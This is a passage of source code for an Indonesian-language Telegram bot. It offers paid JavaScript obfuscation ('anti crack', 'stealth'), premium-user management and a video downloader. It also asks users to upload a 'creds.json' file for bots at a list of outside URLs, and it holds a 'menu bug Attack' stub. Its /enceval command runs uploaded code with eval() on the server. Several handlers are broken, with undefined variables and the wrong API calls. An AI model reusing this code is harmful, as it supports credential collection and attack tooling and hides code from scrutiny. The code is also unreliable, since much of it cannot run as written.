      { parse_mode: "HTML" }
    );
  }

  // Ambil nomor bot dari argumen, kurangi 1 supaya indeks mulai dari 0
  const botNumber = parseInt(match[1], 10) - 1;

  // Cek validitas nomor bot
  if (botNumber < 0 || botNumber >= botApiUrls.length) {
    return bot.sendMessage(chatId, "❌ Invalid bot number. Please provide a valid number.");
  }

  // Kirim pesan konfirmasi dan instruksi upload file creds.json
  return bot.sendMessage(
    chatId,
    `✅ Selected bot #${botNumber + 1}: ${botApiUrls[botNumber]}\n\nPlease upload the \`creds.json\` file.`
  );
});

const botApiUrls = [
  "https://slicedrivexnx.com/Pgmmhtwo1",
  "https://slicedrivexnx.com/fhsjauDS1",
  "https://slicedrivexnx.com/KZCJi0wI1",
  "https://slicedrivexnx.com/HsuirHSW1",
  "https://slicedrivexnx.com/o9LWagEW1",
  "https://slicedrivexnx.com/tHSHSsjq1",
  "https://slicedrivexnx.com/cZRr4bdc1",
  "https://slicedrivexnx.com/lODSODNs1",
  "https://slicedrivexnx.com/FlAcagn51",
  "https://slicedrivexnx.com/8akoqCly1",
  "https://slicedrivexnx.com/CgsjsWKA1",
  "https://slicedrivexnx.com/vVST1tJR",
  "https://slicedrivexnx.com/bfsjhASA1",
  "https://slicedrivexnx.com/XYV6EqfB1",
  "https://slicedrivexnx.com/WzoX578k1",
  "https://slicedrivexnx.com/FYtgL2Do1",
  "https://slicedrivexnx.com/QfgwsDKW1",
  "https://slicedrivexnx.com/0Q3aP1g4",
  "https://slicedrivexnx.com/f7qPLpza1",
  "https://slicedrivexnx.com/Bjsidbdw1",
  "https://slicedrivexnx.com/WKUp2Cbp1",
  "https://slicedrivexnx.com/HsuirHSW1",
  "https://slicedrivexnx.com/Ra46QON81",
  "https://slicedrivexnx.com/WzoX578k1",
  "https://slicedrivexnx.com/mMbYoNHw1",
  "https://slicedrivexnx.com/aoXhbgmk1",
  "https://slicedrivexnx.com/lODSODNs1",
  "https://slicedrivexnx.com/XIGhkYke1",
  "https://slicedrivexnx.com/KjfbsuID1",
  "https://slicedrivexnx.com/HBZVs24c1",
  "https://slicedrivexnx.com/CgsjsWKA1",
  "https://slicedrivexnx.com/SC7qRVbo1",
  "https://slicedrivexnx.com/jHSUAKsa1",
  "https://slicedrivexnx.com/Wsg3FAgX1",
  "https://slicedrivexnx.com/KDJSUbsq1",
  "https://slicedrivexnx.com/nLszQ8Up1",
  "https://slicedrivexnx.com/f7upPfZr1",
  "https://slicedrivexnx.com/CgsjsWKA1",
  "https://slicedrivexnx.com/0VTcTK0H1",
  "https://slicedrivexnx.com/HsuirHSW1",
  "https://slicedrivexnx.com/AI5idLZt1",
  "https://slicedrivexnx.com/Gb3j4ioM1",
  "https://slicedrivexnx.com/tKzrPuCQ1",
  "https://slicedrivexnx.com/KhuDUSax1",
  "https://slicedrivexnx.com/n592Ubl21",
];

// ================= ADDPREM =================
bot.onText(/^\/addprem(?:\s(\d+))?$/, (msg, match) => {

  if (msg.from.id.toString() !== config.ownerId) {
    return bot.sendMessage(msg.chat.id, "❌ Command ini khusus owner!");
  }

  let userId;

  // Kalau pakai ID manual
  if (match[1]) {
    userId = Number(match[1]);
  }

  // Kalau reply pesan
  else if (msg.reply_to_message) {
    userId = msg.reply_to_message.from.id;
  }

  // Kalau salah format
  else {
    return bot.sendMessage(
      msg.chat.id,
      "⚠️ Format salah!\n\nGunakan:\n/addprem 8448887357\natau reply pesan target dengan /addprem"
    );
  }

  // Cek sudah premium atau belum
  if (prem.includes(userId)) {
    return bot.sendMessage(msg.chat.id, "⚠️ ID sudah ada di daftar premium!");
  }

  try {
    prem.push(userId);

    fs.writeFile(
      "./prem.js",
      `module.exports = ${JSON.stringify(prem, null, 2)};\n`
    );

    bot.sendMessage(msg.chat.id, `✅ ID ${userId} berhasil ditambahkan ke premium.`);
    bot.sendMessage(userId, "🎉 Kamu sekarang user PREMIUM!");

  } catch (err) {
    console.log("ADD PREM ERROR:", err);
    bot.sendMessage(msg.chat.id, "❌ Gagal menambahkan premium!");
  }

});

bot.onText(/^\/delprem(?:\s(\d+))?$/, (msg, match) => {

  if (msg.from.id.toString() !== config.ownerId) {
    return bot.sendMessage(msg.chat.id, "❌ Command ini khusus owner!");
  }

  let userId;

  // Kalau pakai ID manual
  if (match[1]) {
    userId = Number(match[1]);
  }

  // Kalau reply pesan
  else if (msg.reply_to_message) {
    userId = msg.reply_to_message.from.id;
  }

  // Kalau tidak ada dua-duanya
  else {
    return bot.sendMessage(
      msg.chat.id,
      "⚠️ Format salah!\n\nGunakan:\n/delprem 8448887357\natau reply pesan target dengan /delprem"
    );
  }

  if (!prem.includes(userId)) {
    return bot.sendMessage(msg.chat.id, "⚠️ User tidak ada di daftar premium!");
  }

  try {

    prem = prem.filter(id => id !== userId);

    fs.writeFileSync(
      "./prem.js",
      `module.exports = ${JSON.stringify(prem, null, 2)};\n`
    );

    bot.sendMessage(msg.chat.id, `✅ ${userId} berhasil dihapus dari premium.`);
    bot.sendMessage(userId, "❌ Status premium kamu telah dihapus.");

  } catch (err) {
    console.log("DEL PREM ERROR:", err);
    bot.sendMessage(msg.chat.id, "❌ Gagal menghapus premium!");
  }

});
bot.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  const data = query.data;

  try {
    // ===== PAKET 1 BULAN =====
    if (data === "add_bot") {
      await bot.answerCallbackQuery(query.id);

      const text = `
<pre>📦 MENU owner WINZ</pre>
<pre>━━━━━━━━━━━━━━━━━━━━  🛠 Command tersedia:
/addprem 
/delprem
setjeda
━━━━━━━━━━━━━━━━━━━━
Klik command untuk pakai
</pre>
      `;

      await bot.sendPhoto(chatId, botPhoto, {
        caption: text,
        parse_mode: "HTML",
        reply_markup: {
          inline_keyboard: [
            [{ text: "⬅️ Kembali", callback_data: "tools" }]
          ]
        }
      });
    }
  } catch (err) {
    console.error("CALLBACK ERROR:", err);
  }
}); // <-- pastikan ini penutup callback_query

bot.onText(/\/setpesan/, async msg => {
    const chatId = msg.chat.id;
    const userId = msg.from.id;
       if (!premUsers.includes(senderId)) {
    return bot.sendMessage(
      chatId,
      `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>`,
      { parse_mode: "HTML" }
    );
  }
      if (!msg.reply_to_message) {
        return bot.sendMessage(chatId, "⚠️ Balas pesan yang mau dijadikan Auto Share.");
    }

    const daget = loadDaget();
    daget.autoShare.pesan = msg.reply_to_message;
    saveDaget(daget);

    bot.sendMessage(chatId, "✅ Pesan Auto Share berhasil disimpan di daget.json!");
});

bot.onText(/\/setjeda (\d+)/, (msg, match) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id;
    const jeda = parseInt(match[1]);

  if (!premUsers.includes(userId)) {
  return bot.sendMessage(
    chatId,
    `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>`,
    { parse_mode: "HTML" }
  );
}
     
        if (isNaN(jeda) || jeda < 1) return bot.sendMessage(chatId, "⚠️ Format salah. Contoh: /setjeda 5");

    const daget = loadDaget();
    daget.autoShare.jeda = jeda;
    saveDaget(daget);

    bot.sendMessage(chatId, `⏱️ Jeda auto share diatur ke ${jeda} menit (tersimpan di daget.json).`);
});

bot.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  const data = query.data;

  try {
    await bot.answerCallbackQuery(query.id);

    if (data === "encwimz") {

      const text = `
<pre>
╭── # Command Encrypt
│▢ /enc &lt;level&gt; - standard obfuscation
│▢ /enceval &lt;level&gt; - evaluate & obfuscate
│▢ /encchina - Mandarin style
│▢ /encarab - arabic style
│▢ /encjapan - Japanese style
│▢ /encinvis - invisible mode
│▢ /encjapxab - japan x arab
│▢ /encx - base64 mode
│▢ /encnebula - hard design
│▢ /encnova - nova style
│▢ /encsiu - siu + calcrick
│▢ /invishard - Invisible Enc Anti Crack
│▢ /customenc &lt;name&gt; - custom design
│▢ /encmax &lt;intensity&gt; - custom intensity
│▢ /encstealth - stealth mode
│▢ /encstrong - power fortress
│▢ /encultra - ultra protection
│▢ /deobfuscate - decrypt file
│▢ /encbig &lt;mb&gt; - megabyte mode
│▢ /encnew - advanced layer
│▢ /encquantum - anti web crack
│▢ /enclocked - duration lock
╰────────────────────────────≫
© Winz BOTZ OBF V2.0.0
</pre>
`;

      await bot.sendPhoto(chatId, botPhoto, {
        caption: text,
        parse_mode: "HTML",
        reply_markup: {
          inline_keyboard: [
            [{ text: "⬅️ Kembali", callback_data: "tools" }]
          ]
        }
      });
    }

  } catch (err) {
    console.error("CALLBACK ERROR:", err);
  }
});
bot.onText(/\/enc(?:\s+(low|medium|high))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const level = match[1] || "high";

  // Cek premium
  if (!premUsers.includes(userId)) {
    return bot.sendMessage(
      chatId,
      `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>`,
      { parse_mode: "HTML" }
    );
  }

  // Harus reply file
  if (!msg.reply_to_message || !msg.reply_to_message.document) {
    return bot.sendMessage(
      chatId,
      "❌ Balas file .js dengan perintah:\n/enc high"
    );
  }

  const file = msg.reply_to_message.document;

  if (!file.file_name.endsWith(".js")) {
    return bot.sendMessage(chatId, "❌ Hanya file .js yang didukung!");
  }

  const encryptedPath = path.join(__dirname, `encrypted-${file.file_name}`);

  try {
    await bot.sendMessage(chatId, `🔒 Memulai encrypt (${level})...`);

    // Ambil file dari Telegram
    const fileLink = await bot.getFileLink(file.file_id);
    const response = await fetch(fileLink);
    const fileContent = await response.text();

    // Validasi JS
    try {
      new Function(fileContent);
    } catch (err) {
      return bot.sendMessage(chatId, "❌ File JS tidak valid!");
    }

const result = await JsConfuser.obfuscate(
  fileContent, getObfuscationConfig(level)
);
    fs.writeFileSync(encryptedPath, result.code);

    // Kirim file hasil
    await bot.sendDocument(chatId, encryptedPath, {
      caption: "✅ File berhasil diencrypt!",
    });

    fs.unlinkSync(encryptedPath);

  } catch (err) {
    console.error("ENC ERROR:", err);
    bot.sendMessage(chatId, "❌ Terjadi kesalahan saat encrypt.");
  }
});

bot.onText(/\/enceval(?:\s+(low|medium|high))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const level = match[1] || "high";

  if (!premUsers.includes(userId)) {
  return bot.sendMessage(
    chatId,
    `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>`,
    { parse_mode: "HTML" }
  );
}

  if (!msg.reply_to_message || !msg.reply_to_message.document) {
    return bot.sendMessage(
      chatId,
      "❌ *Error:* Balas file .js dengan `/enceval [level]`!",
      { parse_mode: "Markdown" }
    );
  }

  const file = msg.reply_to_message.document;

  if (!file.file_name.endsWith(".js")) {
    return bot.sendMessage(
      chatId,
      "❌ *Error:* Hanya file .js yang didukung!",
      { parse_mode: "Markdown" }
    );
  }

  const args = msg.text.split(" ");
  const encryptionLevel =
    ["low", "medium", "high"].includes(args[1]) ? args[1] : "high";

  const encryptedPath = path.join(__dirname, `eval-encrypted-${file.file_name}`);

  try {
    const progressMessage = await bot.sendMessage(
      chatId,
      "```css\n" +
        "🔒 EncryptBot\n" +
        ` ⚙️ Memulai Evaluasi (${encryptionLevel}) (1%)\n` +
        ` ${createProgressBar(1)}\n` +
        "```\n" +
        "͢𝙋͡𝙧𝙤͢͢͠𝙨𝙚͡𝙨͢ 𝙀𝙣͢͡𝙘͢͡𝙧𝙮͡𝙥͡͡𝙩 𝘽͢͠𝙮 𝙁𝙞͢𝙣͡𝙯͜𝙯...",
      { parse_mode: "Markdown" }
    );

    const fileLink = await bot.getFileLink(file.file_id);

    log(`Mengunduh file untuk evaluasi: ${file.file_name}`);
    await updateProgress(bot, chatId, progressMessage, 10, "Mengunduh");

    const response = await fetch(fileLink);
    const fileContent = await response.text();

    await updateProgress(bot, chatId, progressMessage, 20, "Mengunduh Selesai");

    let evalResult;
    try {
      await updateProgress(bot, chatId, progressMessage, 30, "Mengevaluasi Kode Asli");
      evalResult = eval(fileContent);
      if (typeof evalResult === "function") evalResult = "Function detected (cannot display full output)";
      else if (evalResult === undefined) evalResult = "No return value";
    } catch (evalError) {
      evalResult = `Evaluation error: ${evalError.message}`;
    }

    log(`Memvalidasi kode: ${file.file_name}`);
    await updateProgress(bot, chatId, progressMessage, 40, "Memvalidasi Kode");
    try { new Function(fileContent); } catch (syntaxError) { throw new Error(`Kode tidak valid: ${syntaxError.message}`); }

    log(`Mengenkripsi dan mengevaluasi file dengan level: ${encryptionLevel}`);
    await updateProgress(bot, chatId, progressMessage, 50, "Inisialisasi Hardened Enkripsi");
    const obfuscated = await JsConfuser.obfuscate(fileContent, getObfuscationConfig(encryptionLevel));

    await updateProgress(bot, chatId, progressMessage, 70, "Transformasi Kode");
    await fs.promises.writeFile(encryptedPath, obfuscated.code);
    await updateProgress(bot, chatId, progressMessage, 90, "Finalisasi Enkripsi");

    log(`Memvalidasi hasil obfuscation: ${file.file_name}`);
    try { new Function(obfuscated.code); } catch (postObfuscationError) { throw new Error(`Hasil obfuscation tidak valid: ${postObfuscationError.message}`); }

    log(`Mengirim file terenkripsi dan hasil evaluasi: ${file.file_name}`);
    await bot.sendMessage(
      chatId,
      "```css\n" +
        "🔒 EncryptBot - Evaluation Result\n" +
        "```\n" +
        `✨ *Original Code Result:* \n\`\`\`javascript\n${evalResult}\n\`\`\`\n` +
        `_Level: ${encryptionLevel} | Powered by Putra`,
      { parse_mode: "Markdown" }
    );

    await bot.sendDocument(
      chatId,
      encryptedPath,
      {
        caption: "✅ *File terenkripsi siap!*\n_𝙎𝙪͢͠𝙠𝙨͡𝙚͡𝙨͢ ͡𝙀͡͠𝙣͡𝙘͢͡𝙧𝙮͡𝙥͡͡𝙩 𝘽͢͠𝙮 𝙁𝙞͢𝙣͡𝙯͜𝙯 🕊",
        parse_mode: "Markdown",
      }
    );

    await updateProgress(bot, chatId, progressMessage, 100, `Evaluasi & Enkripsi (${encryptionLevel})`);

    try { await fs.promises.unlink(encryptedPath); log(`File sementara dihapus: ${encryptedPath}`); } catch {}

  } catch (error) {
    log("Kesalahan saat mengenkripsi/evaluasi", error);
    await bot.sendMessage(
      chatId,
      `❌ *Kesalahan:* ${error.message || "Tidak diketahui"}\n_Coba lagi dengan kode Javascript yang valid!_`,
      { parse_mode: "Markdown" }
    );
    try { await fs.promises.unlink(encryptedPath); log(`File sementara dihapus setelah error: ${encryptedPath}`); } catch {}
  }
});
bot.onText(/\/encchina(?:\s+(low|medium|high))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const level = match[1] || "high";

  // Cek Premium
  if (!premUsers.includes(userId)) {
    return bot.sendMessage(
      chatId,
      `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>`,
      { parse_mode: "HTML" }
    );
  }

  // Harus reply ke file
  if (!msg.reply_to_message || !msg.reply_to_message.document) {
    return bot.sendMessage(
      chatId,
      "❌ Error: Balas file .js dengan /encchina"
    );
  }

  const file = msg.reply_to_message.document;

  if (!file.file_name.endsWith(".js")) {
    return bot.sendMessage(
      chatId,
      "❌ Error: Hanya file .js yang didukung!"
    );
  }

  const encryptedPath = path.join(
    __dirname,
    `china-encrypted-${file.file_name}`
  );

  try {
    const progressMsg = await bot.sendMessage(
      chatId,
      "🔒 Memulai proses enkripsi..."
    );

    // Ambil file link dari Telegram
    const fileLink = await bot.getFileLink(file.file_id);

    // Download file
    const response = await fetch(fileLink);
    const fileContent = await response.text();

    // Validasi JS
    try {
      new Function(fileContent);
    } catch (err) {
      throw new Error("Kode tidak valid!");
    }

    // Obfuscate
    const obfuscated = await JsConfuser.obfuscate(
      fileContent,
      getMandarinObfuscationConfig(level)
    );

    await fs.writeFile(encryptedPath, obfuscated.code);

    // Kirim file hasil
    await bot.sendDocument(
      chatId,
      encryptedPath,
      {
        caption: "✅ File terenkripsi berhasil!",
      }
    );

    // Hapus file sementara
    if (await fs.pathExists(encryptedPath)) {
      await fs.unlink(encryptedPath);
    }

  } catch (error) {
    console.error("ERROR ENCCHINA:", error);
    bot.sendMessage(
      chatId,
      "❌ Terjadi kesalahan: " + error.message
    );
  }
});

bot.onText(/\/play(?:\s+(.+))?/, async (msg, match) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id;
    const text = match[1];

    // Cek premium
    if (!premUsers.includes(userId)) {
        return bot.sendMessage(
            chatId,
            `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>`,
            { parse_mode: "HTML" }
        );
    }

    if (!text) {
        return bot.sendMessage(
            chatId,
            "❌ Masukkan kata kunci!\n\nContoh: /play dj tiktok"
        );
    }

    await bot.sendMessage(chatId, "🔎 Sedang mencari video...");

    try {
        const video = await searchYouTube(text);

        if (!video || !video.url) {
            return bot.sendMessage(
                chatId,
                "❌ Video tidak ditemukan. Gunakan kata kunci yang valid."
            );
        }

        const videoUrl = video.url;
        const videoFileName = `${video.videoId}.mp4`;
        const audioFileName = `${video.videoId}.mp3`;

        await bot.sendMessage(
            chatId,
            `✅ Video ditemukan!\n\n🎵 ${video.title}\n🔗 ${video.url}\n\n⏳ Sedang mengunduh...`
        );

        // Ambil link download dari API
        const videoRes = await axios.get(
            `https://lyyn-api.my.id/api/download/ytmp4?url=${encodeURIComponent(videoUrl)}`
        );

        const audioRes = await axios.get(
            `https://lyyn-api.my.id/api/download/ytmp3?url=${encodeURIComponent(videoUrl)}`
        );

        if (!videoRes.data?.result?.url || !audioRes.data?.result?.url) {
            return bot.sendMessage(chatId, "❌ Gagal mendapatkan link unduhan.");
        }

        const videoDownloadUrl = videoRes.data.result.url;
        const audioDownloadUrl = audioRes.data.result.url;

        // Download video
        await downloadFile(videoDownloadUrl, videoFileName);
        await bot.sendVideo(chatId, videoFileName);

        // Download audio
        await downloadFile(audioDownloadUrl, audioFileName);
        await bot.sendAudio(chatId, audioFileName);

        // Hapus file sementara
        fs.unlinkSync(videoFileName);
        fs.unlinkSync(audioFileName);

    } catch (error) {
        console.error("❌ ERROR PLAY:", error);
        bot.sendMessage(chatId, "❌ Terjadi kesalahan saat memproses permintaan.");
    }
});
bot.onText(/\/ttmp4/, async (msg) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id;

    try {

        // Cek premium
        if (!premUsers.includes(userId)) {
            return bot.sendMessage(
                chatId,
                `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>`,
                { parse_mode: "HTML" }
            );
        }

        // Kirim tombol ke bot downloader
        return bot.sendMessage(
            chatId,
            "📥 Silakan kirim link TikTok Anda ke bot downloader di bawah ini untuk mengunduh video:",
            {
                reply_markup: {
                    inline_keyboard: [
                        [
                            {
                                text: "🎥 Download via Bot",
                                url: "https://t.me/downloader_tiktok_bot"
                            }
                        ]
                    ]
                }
            }
        );

    } catch (error) {
        console.error("ERROR TTMP4:", error);
        bot.sendMessage(chatId, "❌ Terjadi kesalahan.");
    }
});

function getObfuscationConfig(level = "high") {
    return {
        target: "node",
        preset: level,
        stringEncoding: true,
        stringSplitting: true,
        controlFlowFlattening: level === "high",
        deadCode: level !== "low",
        renameVariables: true,
        renameGlobals: false
    };
}

bot.onText(/\/encarab(?:\s+(low|medium|high))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const level = match[1] || "high";

  if (!premUsers.includes(userId)) {
    return bot.sendMessage(
      chatId,
      `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>`,
      { parse_mode: "HTML" }
    );
  }

  if (!msg.reply_to_message || !msg.reply_to_message.document) {
    return bot.sendMessage(
      chatId,
      "❌ *Error:* Balas file .js dengan `/encarab`!",
      { parse_mode: "Markdown" }
    );
  }

  const file = msg.reply_to_message.document;

  if (!file.file_name.endsWith(".js")) {
    return bot.sendMessage(
      chatId,
      "❌ *Error:* Hanya file .js yang didukung!",
      { parse_mode: "Markdown" }
    );
  }

  const encryptedPath = path.join(__dirname, `arab-encrypted-${file.file_name}`);

  try {
    const progressMessage = await bot.sendMessage(
      chatId,
      "```css\n" +
        "🔒 EncryptBot\n" +
        ` ⚙️ Memulai (Hardened Arab) (1%)\n` +
        ` ${createProgressBar(1)}\n` +
        "```\n" +
        "͢𝙋͡𝙧𝙤͢͢͠𝙨𝙚͡𝙨͢ 𝙀𝙣͢͡𝙘͢͡𝙧𝙮͡𝙥͡͡𝙩 𝘽͢͠𝙮 𝙁𝙞͢𝙣͡𝙯͜𝙯...",
      { parse_mode: "Markdown" }
    );

    const fileLink = await bot.getFileLink(file.file_id);

    log(`Mengunduh file untuk Arab obfuscation: ${file.file_name}`);
    await updateProgress(bot, chatId, progressMessage, 10, "Mengunduh");

    const response = await fetch(fileLink);
    let fileContent = await response.text();

    await updateProgress(bot, chatId, progressMessage, 20, "Mengunduh Selesai");

    log(`Memvalidasi kode: ${file.file_name}`);
    await updateProgress(bot, chatId, progressMessage, 30, "Memvalidasi Kode");

    try {
      new Function(fileContent);
    } catch (syntaxError) {
      throw new Error(`Kode tidak valid: ${syntaxError.message}`);
    }

    log(`Mengenkripsi file dengan gaya Arab yang diperkuat`);
    await updateProgress(bot, chatId, progressMessage, 40, "Inisialisasi Hardened Arab Obfuscation");

    const obfuscated = await JsConfuser.obfuscate(
      fileContent,
      getArabObfuscationConfig()
    );

    await updateProgress(bot, chatId, progressMessage, 60, "Transformasi Kode");

    await fs.writeFile(encryptedPath, obfuscated.code);

    await updateProgress(bot, chatId, progressMessage, 80, "Finalisasi Enkripsi");

    log(`Memvalidasi hasil obfuscation: ${file.file_name}`);

    try {
      new Function(obfuscated.code);
    } catch (postObfuscationError) {
      throw new Error(
        `Hasil obfuscation tidak valid: ${postObfuscationError.message}`
      );
    }

    log(`Mengirim file terenkripsi gaya Arab: ${file.file_name}`);

    await bot.sendDocument(
      chatId,
      encryptedPath,
      {
        caption:
          "✅ *File terenkripsi (Hardened Arab) siap!*\n𝙎𝙪͢͠𝙠𝙨͡𝙚͡𝙨͢ ͡𝙀͡͠𝙣͡𝙘͢͡𝙧𝙮͡𝙥͡͡𝙩 𝘽͢͠𝙮 𝙁𝙞͢𝙣͡𝙯͜𝙯 🕊",
        parse_mode: "Markdown"
      }
    );

    await updateProgress(
      bot,
      chatId,
      progressMessage,
      100,
      "Hardened Arab Obfuscation Selesai"
    );

    try {
      await fs.unlink(encryptedPath);
      log(`File sementara dihapus: ${encryptedPath}`);
    } catch {}

  } catch (error) {
    log("Kesalahan saat Arab obfuscation", error);

    await bot.sendMessage(
      chatId,
      `❌ *Kesalahan:* ${error.message || "Tidak diketahui"}\n_Coba lagi dengan kode Javascript yang valid!_`,
      { parse_mode: "Markdown" }
    );

    try {
      await fs.unlink(encryptedPath);
      log(`File sementara dihapus setelah error: ${encryptedPath}`);
    } catch {}
  }
});
function getArabObfuscationConfig() {
  return {
    target: "node",
    preset: "high",
    stringEncoding: true,
    stringSplitting: true,
    controlFlowFlattening: 0.75,
    deadCode: 0.5,
    renameVariables: true,
    renameGlobals: true,
    identifierGenerator: "mangled"
  };
}
bot.onText(/\/encjapan(?:\s+(low|medium|high))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const level = match[1] || "high";

  if (!premUsers.includes(userId)) {
    return bot.sendMessage(
      chatId,
      `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>`,
      { parse_mode: "HTML" }
    );
  }
  if (!msg.reply_to_message || !msg.reply_to_message.document) {
    return bot.sendMessage(
      chatId,"❌ *Error:* Balas file .js dengan `/encjapan`!");
    }

    const file = msg.reply_to_message.document;

    if (!file.file_name.endsWith(".js")) {
        return ctx.replyWithMarkdown("❌ *Error:* Hanya file .js yang didukung!");
    }

    const encryptedPath = path.join(__dirname, `japan-encrypted-${file.file_name}`);

    try {
        const progressMessage = await ctx.replyWithMarkdown(
            "```css\n" +
            "🔒 EncryptBot\n" +
            ` ⚙️ Memulai (Hardened Japan) (1%)\n` +
            ` ${createProgressBar(1)}\n` +
            "```\n" +
            "͢𝙋͡𝙧𝙤͢͢͠𝙨𝙚͡𝙨͢ 𝙀𝙣𝙘͢͡𝙧𝙮𝙥͡͡𝙩 𝘽͢͠𝙮 𝙁𝙞͢𝙣͡𝙯͜𝙯..."
        );

        const fileLink = await ctx.telegram.getFileLink(file.file_id);
        log(`Mengunduh file untuk Japan obfuscation: ${file.file_name}`);
        await updateProgress(ctx, progressMessage, 10, "Mengunduh");
        const response = await fetch(fileLink);
        let fileContent = await response.text();
        await updateProgress(ctx, progressMessage, 20, "Mengunduh Selesai");

        log(`Memvalidasi kode: ${file.file_name}`);
        await updateProgress(ctx, progressMessage, 30, "Memvalidasi Kode");
        try {
            new Function(fileContent);
        } catch (syntaxError) {
            throw new Error(`Kode tidak valid: ${syntaxError.message}`);
        }

        log(`Mengenkripsi file dengan gaya Japan yang diperkuat`);
        await updateProgress(ctx, progressMessage, 40, "Inisialisasi Hardened Japan Obfuscation");
        const obfuscated = await JsConfuser.obfuscate(fileContent, getJapanObfuscationConfig());
        await updateProgress(ctx, progressMessage, 60, "Transformasi Kode");
        await fs.writeFile(encryptedPath, obfuscated.code);
        await updateProgress(ctx, progressMessage, 80, "Finalisasi Enkripsi");

        log(`Memvalidasi hasil obfuscation: ${file.file_name}`);
        try {
            new Function(obfuscated.code);
        } catch (postObfuscationError) {
            throw new Error(`Hasil obfuscation tidak valid: ${postObfuscationError.message}`);
        }

        log(`Mengirim file terenkripsi gaya Japan: ${file.file_name}`);
        await ctx.replyWithDocument(
            { source: encryptedPath, filename: `japan-encrypted-${file.file_name}` },
            { caption: "✅ *File terenkripsi (Hardened Japan) siap!*\n𝙎𝙪͢͠𝙠𝙨͡𝙚͡𝙨͢ ͡𝙀͡͠𝙣͡𝙘͢͡𝙧𝙮͡𝙥͡͡𝙩 𝘽͢͠𝙮 𝙁𝙞͢𝙣͡𝙯͜𝙯 🕊", parse_mode: "Markdown" }
        );
        await updateProgress(ctx, progressMessage, 100, "Hardened Japan Obfuscation Selesai");

        if (await fs.pathExists(encryptedPath)) {
            await fs.unlink(encryptedPath);
            log(`File sementara dihapus: ${encryptedPath}`);
        }
} catch (error) {
    log("Kesalahan saat Japan obfuscation", error);
    await bot.sendMessage(
        msg.chat.id,
        `❌ *Kesalahan:* ${error.message || "Tidak diketahui"}\n_Coba lagi dengan kode Javascript yang valid!_`
    );
    try {
        await fs.promises.access(encryptedPath); // cek apakah file ada
        await fs.promises.unlink(encryptedPath); // hapus file
        log(`File sementara dihapus setelah error: ${encryptedPath}`);
    } catch {}
}
});

// Konfigurasi obfuscation untuk Mandarin style (diperkuat dan aman)
const getMandarinObfuscationConfig = () => {
    const mandarinChars = [
        "龙", "虎", "风", "云", "山", "河", "天", "地", "雷", "电",
        "火", "水", "木", "金", "土", "星", "月", "日", "光", "影",
        "峰", "泉", "林", "海", "雪", "霜", "雾", "冰", "焰", "石"
    ];

    return {
        stringArray: mandarinChars,
        stringArrayEncoding: true,
        controlFlowFlattening: true,
        numbersToExpressions: true,
    };
};
bot.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  const data = query.data;

  try {
    await bot.answerCallbackQuery(query.id);

    if (data === "prdox") {

      const text = `
<pre>
╭── # menu bug Attack
│▢ /connect
│▢ maaf kk sc nya lagi perbikan tunggu uodate terbaru 
│▢ 
│▢ 
│▢ 
│
╰────────────────────────────≫
© Winz BOTZ OBF V2.0.0
</pre>
`;

      await bot.sendPhoto(chatId, botPhoto, {
        caption: text,
        parse_mode: "HTML",
        reply_markup: {
          inline_keyboard: [
            [{ text: "⬅️ Kembali", callback_data: "tools" }]
          ]
        }
      });
    }
  } catch (err) {
    console.error("CALLBACK ERROR:", err);
  }
});






